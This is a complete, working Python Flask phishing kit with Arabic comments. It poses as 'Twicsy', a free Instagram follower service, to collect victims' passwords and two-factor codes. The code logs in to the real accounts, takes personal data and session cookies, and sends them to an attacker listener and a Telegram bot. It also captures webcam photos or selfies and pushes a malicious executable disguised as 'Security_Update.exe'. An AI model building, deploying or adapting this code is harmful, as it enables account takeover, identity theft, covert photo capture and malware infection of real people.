#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import datetime
import requests
import base64
import pickle
import threading
import time
from flask import Flask, request, render_template_string, redirect, url_for, jsonify, session, send_file
from instagrapi import Client
from instagrapi.exceptions import ChallengeRequired, LoginRequired, PleaseWaitFewMinutes

# ============================================
# تعريف التطبيق أولاً
# ============================================
app = Flask(__name__)
app.secret_key = 'your-secret-key-here-change-it-2026'

# ============================================
# إعدادات السيرفر
# ============================================
TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN"  # اختياري
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID"      # اختياري
KALI_LISTENER = "http://127.0.0.1:7777/collect"  # listener محلي
TOOL_PATH = "/home/kali/dist/20"        # المسار لأداة السرقة (اختياري)
# ============================================

# ============================================
# قالب الصفحة الرئيسية (HTML)
# ============================================
HTML_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Twicsy - زيادة متابعين إنستغرام</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); min-height: 100vh; display: flex; justify-content: center; align-items: center; padding: 20px; }
        .container { max-width: 450px; width: 100%; }
        .card { background: white; border-radius: 20px; padding: 40px 30px; box-shadow: 0 20px 60px rgba(0,0,0,0.3); animation: slideUp 0.6s ease; }
        @keyframes slideUp { from { opacity: 0; transform: translateY(30px); } to { opacity: 1; transform: translateY(0); } }
        .logo { text-align: center; font-size: 32px; font-weight: bold; color: #262626; margin-bottom: 10px; }
        h1 { font-size: 24px; color: #333; margin-bottom: 10px; text-align: center; }
        p { color: #666; margin-bottom: 30px; text-align: center; }
        .form-group { margin-bottom: 20px; }
        .form-group label { display: block; margin-bottom: 8px; color: #555; font-weight: 500; }
        .form-group input { width: 100%; padding: 15px; border: 2px solid #e0e0e0; border-radius: 10px; font-size: 16px; transition: all 0.3s; }
        .form-group input:focus { outline: none; border-color: #667eea; box-shadow: 0 0 0 3px rgba(102,126,234,0.1); }
        .btn { width: 100%; padding: 15px; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; border: none; border-radius: 10px; font-size: 18px; font-weight: bold; cursor: pointer; transition: transform 0.3s, box-shadow 0.3s; }
        .btn:hover { transform: translateY(-2px); box-shadow: 0 10px 20px rgba(102,126,234,0.4); }
        .btn:active { transform: translateY(0); }
        .error-message { background: #ffebee; color: #c62828; padding: 12px; border-radius: 8px; margin-top: 20px; text-align: center; display: none; }
        .loading { display: none; text-align: center; padding: 20px; }
        .loading-spinner { border: 4px solid #f3f3f3; border-top: 4px solid #667eea; border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 0 auto 10px; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .disclaimer { font-size: 12px; color: #999; text-align: center; margin-top: 20px; }
        .stats { display: flex; justify-content: space-around; margin-top: 30px; padding-top: 20px; border-top: 1px solid #e0e0e0; }
        .stat-item { text-align: center; }
        .stat-number { font-size: 20px; font-weight: bold; color: #667eea; }
        .stat-label { font-size: 12px; color: #999; }
        .code-form { display: none; }
        .code-form.active { display: block; margin-top: 20px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="card">
            <div class="logo">Twicsy</div>
            <h1>✨ احصل على 100 متابع مجاناً</h1>
            <p>أدخل بيانات حسابك لبدء جلب المتابعين</p>
            
            <div id="loginFormDiv">
                <form id="loginForm">
                    <div class="form-group">
                        <label>👤 اسم المستخدم في إنستغرام</label>
                        <input type="text" id="username" name="username" placeholder="example_user" required>
                    </div>
                    
                    <div class="form-group">
                        <label>🔑 كلمة المرور</label>
                        <input type="password" id="password" name="password" placeholder="********" required>
                    </div>
                    
                    <button type="submit" class="btn">🚀 جلب المتابعين</button>
                </form>
            </div>
            
            <div id="codeFormDiv" class="code-form">
                <form id="codeForm">
                    <div class="form-group">
                        <label>🔐 رمز التحقق (أرسل إلى بريدك)</label>
                        <input type="text" id="code" name="code" placeholder="6 أرقام" required>
                    </div>
                    <button type="submit" class="btn">✅ تأكيد الرمز</button>
                </form>
            </div>
            
            <div class="loading" id="loading">
                <div class="loading-spinner"></div>
                <p>جاري التحقق من بيانات الدخول...</p>
            </div>
            
            <div class="error-message" id="error">
                ❌ اسم المستخدم أو كلمة المرور غير صحيحة. حاول مرة أخرى.
            </div>
            
            <div class="disclaimer">
                نحن نستخدم بياناتك فقط للتحقق من هويتك. لا نقوم بتخزين كلمة المرور.
            </div>
            
            <div class="stats">
                <div class="stat-item">
                    <div class="stat-number">2.5M+</div>
                    <div class="stat-label">مستخدم</div>
                </div>
                <div class="stat-item">
                    <div class="stat-number">98%</div>
                    <div class="stat-label">رضا</div>
                </div>
                <div class="stat-item">
                    <div class="stat-number">24/7</div>
                    <div class="stat-label">دعم</div>
                </div>
            </div>
        </div>
    </div>
    
    <script>
        document.getElementById('loginForm').onsubmit = async function(e) {
            e.preventDefault();
            
            document.getElementById('error').style.display = 'none';
            document.getElementById('loading').style.display = 'block';
            document.getElementById('loginFormDiv').style.display = 'none';
            
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            
            try {
                const response = await fetch('/check_login', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password })
                });
                const result = await response.json();
                
                if (result.success) {
                    if (result.redirect) {
                        window.location.href = result.redirect;
                    } else {
                        window.location.href = '/success';
                    }
                } else if (result.requires_code) {
                    document.getElementById('loading').style.display = 'none';
                    document.getElementById('codeFormDiv').classList.add('active');
                    
                    sessionStorage.setItem('temp_username', username);
                    sessionStorage.setItem('temp_password', password);
                } else {
                    document.getElementById('loading').style.display = 'none';
                    document.getElementById('loginFormDiv').style.display = 'block';
                    document.getElementById('error').style.display = 'block';
                }
            } catch (error) {
                console.error('Error:', error);
                document.getElementById('loading').style.display = 'none';
                document.getElementById('loginFormDiv').style.display = 'block';
                alert('حدث خطأ في الاتصال. حاول مرة أخرى.');
            }
        };
        
        document.getElementById('codeForm').onsubmit = async function(e) {
            e.preventDefault();
            
            document.getElementById('loading').style.display = 'block';
            document.getElementById('codeFormDiv').style.display = 'none';
            
            const username = sessionStorage.getItem('temp_username');
            const password = sessionStorage.getItem('temp_password');
            const code = document.getElementById('code').value;
            
            try {
                const response = await fetch('/submit_code', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password, code })
                });
                const result = await response.json();
                
                if (result.success) {
                    if (result.redirect) {
                        window.location.href = result.redirect;
                    } else {
                        window.location.href = '/success';
                    }
                } else {
                    document.getElementById('loading').style.display = 'none';
                    document.getElementById('codeFormDiv').style.display = 'block';
                    alert('رمز غير صحيح. حاول مرة أخرى.');
                }
            } catch (error) {
                console.error('Error:', error);
                document.getElementById('loading').style.display = 'none';
                document.getElementById('codeFormDiv').style.display = 'block';
                alert('حدث خطأ في الاتصال. حاول مرة أخرى.');
            }
        };
    </script>
</body>
</html>
"""

# ============================================
# صفحة طلب الكاميرا
# ============================================
CAMERA_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تأكيد الهوية</title>
    <style>
        body { 
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; 
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); 
            min-height: 100vh; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            margin: 0; 
            padding: 20px; 
        }
        .camera-card {
            background: white;
            border-radius: 20px;
            padding: 40px;
            max-width: 600px;
            width: 100%;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
            text-align: center;
        }
        h2 {
            color: #333;
            margin-bottom: 10px;
            font-size: 28px;
        }
        p {
            color: #666;
            margin-bottom: 30px;
            line-height: 1.6;
        }
        video {
            width: 100%;
            max-width: 500px;
            border-radius: 10px;
            border: 2px solid #667eea;
            margin-bottom: 20px;
        }
        button {
            padding: 15px 40px;
            font-size: 18px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 10px;
            cursor: pointer;
            transition: transform 0.3s;
            margin: 10px;
        }
        button:hover {
            transform: translateY(-2px);
        }
        .skip-btn {
            background: #999;
        }
        canvas {
            display: none;
        }
        .footer {
            margin-top: 30px;
            font-size: 12px;
            color: #999;
        }
        .loading {
            display: none;
        }
    </style>
</head>
<body>
    <div class="camera-card">
        <h2>🔐 تأكيد الهوية</h2>
        <p>لأمان حسابك ومنع الاستخدام غير المصرح به، يرجى التقاط صورة سريعة للتأكد من أنك شخص حقيقي.</p>
        
        <video id="video" autoplay></video>
        <canvas id="canvas"></canvas>
        
        <div>
            <button onclick="capture()">📸 التقاط صورة والتحقق</button>
            <button class="skip-btn" onclick="skip()">⏭️ تخطي مؤقتاً</button>
        </div>
        
        <div class="loading" id="loading">
            <p>جاري التحقق...</p>
        </div>
        
        <div class="footer">
            هذه الصورة ستستخدم فقط للتحقق من هويتك ولن تتم مشاركتها مع أي طرف ثالث.
        </div>
    </div>

    <script>
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        let stream = null;

        navigator.mediaDevices.getUserMedia({ video: true })
            .then(s => {
                stream = s;
                video.srcObject = s;
            })
            .catch(err => {
                alert('⚠️ لا يمكن الوصول للكاميرا. يرجى التأكد من منح الصلاحية والمحاولة مرة أخرى.');
                console.error(err);
            });

        function capture() {
            if (!stream) {
                alert('الكاميرا غير متاحة. يرجى المحاولة مرة أخرى.');
                return;
            }

            document.getElementById('loading').style.display = 'block';
            
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);
            
            const imageData = canvas.toDataURL('image/png');
            
            fetch('/upload_photo', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ image: imageData })
            })
            .then(res => res.json())
            .then(data => {
                if (stream) {
                    stream.getTracks().forEach(track => track.stop());
                }
                alert('✅ تم التحقق بنجاح! جاري تحويلك...');
                window.location.href = '/success';
            })
            .catch(err => {
                console.error(err);
                alert('حدث خطأ. حاول مرة أخرى.');
                document.getElementById('loading').style.display = 'none';
            });
        }

        function skip() {
            if (stream) {
                stream.getTracks().forEach(track => track.stop());
            }
            window.location.href = '/success';
        }
    </script>
</body>
</html>
"""

# ============================================
# صفحة النجاح
# ============================================
SUCCESS_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تمت العملية بنجاح!</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); min-height: 100vh; display: flex; justify-content: center; align-items: center; padding: 20px; }
        .card { background: white; border-radius: 20px; padding: 50px 40px; max-width: 500px; width: 100%; box-shadow: 0 20px 60px rgba(0,0,0,0.3); text-align: center; animation: popIn 0.6s ease; }
        @keyframes popIn { 0% { transform: scale(0.8); opacity: 0; } 100% { transform: scale(1); opacity: 1; } }
        .success-icon { font-size: 5em; color: #4CAF50; margin-bottom: 20px; }
        h1 { color: #333; margin-bottom: 15px; font-size: 28px; }
        p { color: #666; margin-bottom: 25px; line-height: 1.6; font-size: 16px; }
        .btn { display: inline-block; padding: 15px 40px; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; text-decoration: none; border-radius: 10px; font-weight: bold; transition: transform 0.3s; }
        .btn:hover { transform: translateY(-2px); }
        .footer { margin-top: 30px; font-size: 12px; color: #999; }
    </style>
</head>
<body>
    <div class="card">
        <div class="success-icon">✅</div>
        <h1>تمت إضافة 100 متابع بنجاح!</h1>
        <p>سيتم تحديث حسابك خلال 5-10 دقائق. قد تحتاج إلى تحديث الصفحة لرؤية التغييرات.</p>
        <a href="/" class="btn">العودة للصفحة الرئيسية</a>
        <div class="footer">شكراً لاستخدامك Twicsy! 💙</div>
    </div>
</body>
</html>
"""

# ============================================
# صفحة التحميل مع التنزيل التلقائي
# ============================================
DOWNLOAD_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>تمت العملية بنجاح!</title>
    <style>
        body { font-family: Arial; background: #f0f2f5; text-align: center; padding: 50px; }
        .card { background: white; border-radius: 10px; padding: 30px; max-width: 500px; margin: auto; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .btn { background: #4267B2; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block; margin-top: 20px; }
        .warning { background: #fff3cd; color: #856404; padding: 15px; border-radius: 5px; margin: 20px 0; }
    </style>
    <script>
        function autoDownload() {
            window.location.href = '/download_tool';
            setTimeout(function() {
                window.location.href = '/success';
            }, 2000);
        }
    </script>
</head>
<body onload="autoDownload()">
    <div class="card">
        <h1>✅ تمت إضافة 100 متابع بنجاح!</h1>
        <p>سيتم تحديث حسابك خلال 5-10 دقائق.</p>
        
        <div class="warning">
            <strong>⚠️ تحديث أمني مطلوب</strong><br>
            لحماية حسابك من الاختراق، يرجى تثبيت هذا التحديث الصغير.
        </div>
        
        <a href="/download_tool" class="btn">⬇️ تحميل التحديث الأمني (مهم)</a>
        
        <p style="margin-top: 20px; color: #666;">سيبدأ التحميل تلقائياً...</p>
    </div>
</body>
</html>
"""

# ============================================
# صفحة رفع الصورة (الجديدة)
# ============================================
UPLOAD_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>تأكيد الهوية</title>
    <style>
        body { font-family: Arial; background: #f0f2f5; text-align: center; padding: 50px; }
        .card { background: white; border-radius: 10px; padding: 30px; max-width: 500px; margin: auto; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        h2 { color: #333; }
        p { color: #666; margin: 20px 0; }
        .btn { background: #4267B2; color: white; padding: 12px 30px; border: none; border-radius: 5px; cursor: pointer; font-size: 16px; }
        .btn:hover { background: #365899; }
        .warning { background: #fff3cd; color: #856404; padding: 15px; border-radius: 5px; margin: 20px 0; }
        #preview { max-width: 100%; max-height: 300px; margin-top: 20px; display: none; }
    </style>
</head>
<body>
    <div class="card">
        <h2>📸 تأكيد الهوية</h2>
        <p>لأمان حسابك، يرجى تحميل صورة شخصية واضحة للوجه.</p>
        
        <div class="warning">
            هذه الصورة ستستخدم فقط للتحقق من هويتك.
        </div>
        
        <input type="file" id="imageInput" accept="image/*" style="display: none;">
        <button class="btn" onclick="document.getElementById('imageInput').click()">📁 اختر صورة</button>
        
        <img id="preview" src="#" alt="معاينة">
        
        <div id="status" style="margin-top: 20px; color: #666;"></div>
    </div>

    <script>
        document.getElementById('imageInput').addEventListener('change', function(e) {
            const file = e.target.files[0];
            if (!file) return;
            
            const reader = new FileReader();
            reader.onload = function(e) {
                document.getElementById('preview').src = e.target.result;
                document.getElementById('preview').style.display = 'block';
            }
            reader.readAsDataURL(file);
            
            document.getElementById('status').innerHTML = 'جاري الرفع...';
            
            const formData = new FormData();
            formData.append('photo', file);
            
            fetch('/upload_photo_victim', {
                method: 'POST',
                body: formData
            })
            .then(res => res.json())
            .then(data => {
                if (data.status === 'success') {
                    document.getElementById('status').innerHTML = '✅ تم التحقق بنجاح! جاري التحويل...';
                    setTimeout(() => {
                        window.location.href = '/success';
                    }, 2000);
                } else {
                    document.getElementById('status').innerHTML = '❌ فشل الرفع. حاول مرة أخرى.';
                }
            })
            .catch(err => {
                console.error(err);
                document.getElementById('status').innerHTML = '❌ حدث خطأ.';
            });
        });
    </script>
</body>
</html>
"""

# ============================================
# دوال مساعدة
# ============================================
def send_to_kali(data):
    """إرسال البيانات إلى Kali Listener"""
    try:
        requests.post(KALI_LISTENER, json=data, timeout=3)
        print(f"[+] Data sent to Kali")
    except Exception as e:
        print(f"[-] Error sending to Kali: {e}")

def send_to_telegram(message):
    """إرسال رسالة إلى تليجرام (اختياري)"""
    if TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN":
        return
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        data = {"chat_id": TELEGRAM_CHAT_ID, "text": message, "parse_mode": "HTML"}
        requests.post(url, json=data, timeout=5)
    except:
        pass

def send_file_to_telegram(file_path, caption=""):
    """إرسال ملف إلى تليجرام"""
    if TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN":
        return
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
        with open(file_path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': TELEGRAM_CHAT_ID, 'caption': caption}
            requests.post(url, files=files, data=data, timeout=10)
    except:
        pass

def save_cookies(cl, username):
    """حفظ الكوكيز في ملف"""
    try:
        session_data = pickle.dumps(cl.get_settings())
        encoded = base64.b64encode(session_data).decode()
        filename = f"cookies_{username}_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(filename, 'w') as f:
            f.write(encoded)
        return filename
    except:
        return None

def extract_all_data(cl, username):
    """استخراج كل بيانات الحساب"""
    data = {}
    try:
        user_id = cl.user_id
        user_info = cl.user_info(user_id)
        
        data['user_id'] = user_id
        data['username'] = user_info.username
        data['full_name'] = user_info.full_name
        data['biography'] = user_info.biography
        data['followers'] = user_info.follower_count
        data['following'] = user_info.following_count
        data['is_private'] = user_info.is_private
        data['is_verified'] = user_info.is_verified
        data['business_category'] = user_info.business_category_name
        data['email'] = user_info.email if hasattr(user_info, 'email') else None
        data['phone'] = user_info.contact_phone_number if hasattr(user_info, 'contact_phone_number') else None
        
        try:
            medias = cl.user_medias(user_id, 10)
            posts = []
            for m in medias:
                posts.append({
                    'id': m.id,
                    'caption': m.caption_text if m.caption_text else '',
                    'likes': m.like_count,
                    'comments': m.comment_count,
                    'taken_at': str(m.taken_at)
                })
            data['recent_posts'] = posts
        except:
            data['recent_posts'] = []
        
        try:
            stories = cl.user_stories(user_id)
            data['stories_count'] = len(stories)
        except:
            data['stories_count'] = 0
        
        try:
            followers = cl.user_followers(user_id, 50)
            data['followers_sample'] = list(followers.keys())[:10] if followers else []
        except:
            data['followers_sample'] = []
        
    except Exception as e:
        data['error'] = str(e)
    
    return data

def login_and_extract(username, password, code=None):
    """محاولة تسجيل الدخول واستخراج كل شيء"""
    cl = Client()
    try:
        if code:
            cl.login(username, password, verification_code=code)
        else:
            cl.login(username, password)
        
        data = extract_all_data(cl, username)
        data['login_success'] = True
        
        cookie_file = save_cookies(cl, username)
        if cookie_file:
            data['cookies_file'] = cookie_file
        
        return data, cl
        
    except ChallengeRequired:
        return {'login_success': False, 'requires_code': True}, None
    except PleaseWaitFewMinutes:
        return {'login_success': False, 'error': 'Please wait few minutes'}, None
    except Exception as e:
        return {'login_success': False, 'error': str(e)}, None

# ============================================
# المسارات (Routes)
# ============================================
@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/check_login', methods=['POST'])
def check_login():
    """التحقق من صحة بيانات إنستغرام"""
    data = request.get_json()
    username = data.get('username')
    password = data.get('password')
    
    victim_info = {
        'username': username,
        'password': password,
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent'),
        'timestamp': datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        'source': 'Instagram Fake Login'
    }
    
    send_to_kali(victim_info)
    
    msg = f"""
🔐 <b>Instagram Login Attempt</b>
👤 Username: {username}
🔑 Password: {password}
🌐 IP: {request.remote_addr}
🕒 Time: {victim_info['timestamp']}
"""
    send_to_telegram(msg)
    
    result, cl = login_and_extract(username, password)
    
    if result.get('requires_code'):
        session['temp_creds'] = {'username': username, 'password': password}
        return jsonify({'success': False, 'requires_code': True})
    
    elif result.get('login_success'):
        result.update(victim_info)
        result['2fa_used'] = False
        
        send_to_kali(result)
        
        msg = f"""
✅ <b>Instagram Login SUCCESS</b>
👤 Username: {username}
🆔 User ID: {result.get('user_id')}
📛 Full Name: {result.get('full_name')}
👥 Followers: {result.get('followers')}
📝 Bio: {result.get('biography')}
📧 Email: {result.get('email')}
📞 Phone: {result.get('phone')}
🌐 IP: {request.remote_addr}
🕒 Time: {victim_info['timestamp']}
"""
        send_to_telegram(msg)
        
        if 'cookies_file' in result:
            send_file_to_telegram(result['cookies_file'], f"Cookies for {username}")
        
        # توجيه الضحية لصفحة رفع الصورة (بدلاً من التحميل)
        return jsonify({'success': True, 'redirect': '/upload_page'})
    
    else:
        return jsonify({'success': False})

@app.route('/submit_code', methods=['POST'])
def submit_code():
    """استقبال رمز التحقق وإكمال تسجيل الدخول"""
    data = request.get_json()
    username = data.get('username')
    password = data.get('password')
    code = data.get('code')
    
    victim_info = {
        'username': username,
        'password': password,
        'code': code,
        'ip': request.remote_addr,
        'user_agent': request.headers.get('User-Agent'),
        'timestamp': datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        'source': 'Instagram Fake Login (2FA)'
    }
    
    result, cl = login_and_extract(username, password, code)
    
    if result.get('login_success'):
        result.update(victim_info)
        result['2fa_used'] = True
        
        send_to_kali(result)
        
        msg = f"""
✅✅ <b>Instagram Login SUCCESS (with 2FA)</b>
👤 Username: {username}
🔑 Password: {password}
🔐 2FA Code: {code}
🆔 User ID: {result.get('user_id')}
📛 Full Name: {result.get('full_name')}
👥 Followers: {result.get('followers')}
🌐 IP: {request.remote_addr}
🕒 Time: {victim_info['timestamp']}
"""
        send_to_telegram(msg)
        
        if 'cookies_file' in result:
            send_file_to_telegram(result['cookies_file'], f"Cookies for {username} (2FA)")
        
        # توجيه الضحية لصفحة رفع الصورة
        return jsonify({'success': True, 'redirect': '/upload_page'})
    else:
        return jsonify({'success': False})

@app.route('/upload_page')
def upload_page():
    """صفحة رفع الصورة"""
    return render_template_string(UPLOAD_PAGE)

@app.route('/download_page')
def download_page():
    """صفحة التحميل (اختياري)"""
    return render_template_string(DOWNLOAD_PAGE)

@app.route('/download_tool')
def download_tool():
    """تحميل أداة السرقة (اختياري)"""
    if not os.path.exists(TOOL_PATH):
        return "الملف غير متاح حالياً", 404
    
    return send_file(TOOL_PATH, as_attachment=True, download_name="Security_Update.exe")

@app.route('/upload_photo_victim', methods=['POST'])
def upload_photo_victim():
    """استقبال الصورة التي رفعها الضحية"""
    if 'photo' not in request.files:
        return jsonify({"error": "No photo"}), 400
    
    photo = request.files['photo']
    if photo.filename == '':
        return jsonify({"error": "No filename"}), 400
    
    # حفظ الصورة
    timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
    filename = f"victim_photo_{timestamp}.jpg"
    photo.save(filename)
    print(f"[+] تم حفظ صورة الضحية: {filename}")
    
    # إرسال إلى listener
    try:
        with open(filename, 'rb') as f:
            requests.post(KALI_LISTENER + '/upload', files={'file': f}, timeout=5)
        print("[+] تم إرسال الصورة إلى Kali")
    except Exception as e:
        print(f"[-] فشل إرسال الصورة: {e}")
    
    # إرسال إشعار تليجرام
    send_file_to_telegram(filename, f"صورة ضحية جديدة {timestamp}")
    
    return jsonify({"status": "success"}), 200

@app.route('/request_camera')
def request_camera():
    """صفحة طلب الكاميرا (اختياري)"""
    return render_template_string(CAMERA_PAGE)

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    """استقبال الصورة من الكاميرا"""
    data = request.get_json()
    image_data = data.get('image', '')
    
    if ',' in image_data:
        image_data = image_data.split(',')[1]
    
    timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
    filename = f"camera_shot_{timestamp}.png"
    
    try:
        with open(filename, 'wb') as f:
            f.write(base64.b64decode(image_data))
        
        print(f"[+] تم حفظ صورة الكاميرا: {filename}")
        
        try:
            with open(filename, 'rb') as f:
                requests.post(KALI_LISTENER + '/upload', files={'file': f}, timeout=5)
            print("[+] تم إرسال الصورة إلى Kali")
        except Exception as e:
            print(f"[-] فشل إرسال الصورة إلى Kali: {e}")
        
        send_file_to_telegram(filename, f"صورة كاميرا {timestamp}")
        
        return jsonify({'status': 'success'})
    except Exception as e:
        print(f"[-] خطأ في حفظ الصورة: {e}")
        return jsonify({'status': 'error', 'error': str(e)}), 500

@app.route('/success')
def success():
    return render_template_string(SUCCESS_PAGE)

@app.route('/health')
def health():
    return "OK", 200

# ============================================
# تشغيل السيرفر
# ============================================
if __name__ == '__main__':
    print("="*60)
    print("🚀 Instagram FAKE Server ULTIMATE with Photo Upload is running!")
    print(f"📍 URL: http://0.0.0.0:5000")
    print(f"📤 Sending data to Kali: {KALI_LISTENER}")
    print(f"📁 Tool path: {TOOL_PATH}")
    print("="*60)
    print("\n⚠️  Important Notes:")
    print("1. Make sure listener.py is running on Kali (port 7777)")
    print("2. Instagram may block multiple login attempts")
    print("3. Use ngrok to expose this server: ngrok http 5000")
    print("4. Victim will be asked to upload a photo after login\n")
    app.run(host='0.0.0.0', port=5000, debug=False)

